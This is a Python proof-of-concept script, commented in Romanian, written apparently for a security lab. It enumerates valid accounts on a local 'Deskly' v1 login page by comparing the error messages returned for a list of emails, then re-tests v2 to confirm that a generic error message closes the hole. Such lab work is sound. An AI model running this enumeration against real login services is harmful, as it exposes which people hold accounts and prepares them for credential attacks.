import requests
import argparse
TEST_EMAILS = [
    "admin@deskly.com",
    "manager@deskly.com",
    "test@test.com",
    "user@deskly.com",
    "gabriela@unibuc.ro",
    "inexistent@xyz123.com",
    "fake@noreply.com",
    "john.doe@deskly.com",
]


def enumerate_users(target: str):
    login_url = f"{target}/login"
    print(f"\n{'='*60}")
    print(f"[PoC] User Enumeration Attack – Deskly v1")
    print(f"[PoC] Target: {login_url}")
    print(f"{'='*60}\n")

    session = requests.Session()
    existing_users = []
    not_found = []

    for email in TEST_EMAILS:
        try:
            resp = session.post(
                login_url,
                data={"email": email, "password": "wrong_password_xyz"},
                allow_redirects=True,
                timeout=5
            )

            body = resp.text


            if "Utilizatorul nu există" in body:
                print(f"  [✗] {email:<35} → USER INEXISTENT")
                not_found.append(email)
            elif "Parolă incorectă" in body:
                print(f"  [✓] {email:<35} → USER EXISTĂ! (parolă greșită)")
                existing_users.append(email)
            elif "dashboard" in resp.url:
                print(f"  [✓] {email:<35} → AUTENTIFICAT! (parolă goală acceptată?)")
                existing_users.append(email)
            else:
                print(f"  [?] {email:<35} → Răspuns neclar: {resp.status_code}")

        except requests.ConnectionError:
            print(f"[!] Nu se poate conecta la {target}. Verificați că v1 rulează.")
            return

    print(f"\n{'='*60}")
    print(f"REZULTAT ENUMERARE:")
    print(f"  Utilizatori EXISTENȚI ({len(existing_users)}): {existing_users}")
    print(f"  Utilizatori INEXISTENȚI ({len(not_found)}): {not_found}")
    print(f"{'='*60}")
    print(f"\n[→] Vulnerabilitate confirmată: atacatorul a identificat {len(existing_users)} conturi valide.")
    print(f"[→] Fix în v2: mesaj generic 'Credențiale invalide.' pentru orice eroare.")


def test_v2_fix(target_v2: str):
    login_url = f"{target_v2}/login"
    print(f"\n{'='*60}")
    print(f"[Re-test] Testare v2 (port 5001)...")

    session = requests.Session()
    messages = set()

    for email in ["admin@deskly.com", "inexistent@xyz.com"]:
        resp = session.post(
            login_url,
            data={"email": email, "password": "wrong"},
            allow_redirects=True,
            timeout=5
        )
        body = resp.text
        if "Credențiale invalide" in body:
            messages.add("Credențiale invalide.")
            print(f"  {email:<35} → 'Credențiale invalide.' (generic ✅)")

    if len(messages) == 1:
        print(f"\n[✓] v2 returnează același mesaj generic. User enumeration PREVENIT.")
    else:
        print(f"\n[✗] v2 are încă mesaje diferite!")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="PoC User Enumeration – Deskly")
    parser.add_argument("--target", default="http://127.0.0.1:5000", help="URL v1")
    parser.add_argument("--target-v2", default="http://127.0.0.1:5001", help="URL v2 pentru re-test")
    args = parser.parse_args()

    print("\n[!] ATENȚIE: Script creat exclusiv pentru scopuri educaționale.")
    print("[!] Rulați DOAR pe medii de laborator proprii.\n")

    enumerate_users(args.target)

    try:
        test_v2_fix(args.target_v2)
    except Exception:
        print("[!] v2 nu este pornit sau nu este accesibil pe port 5001.")
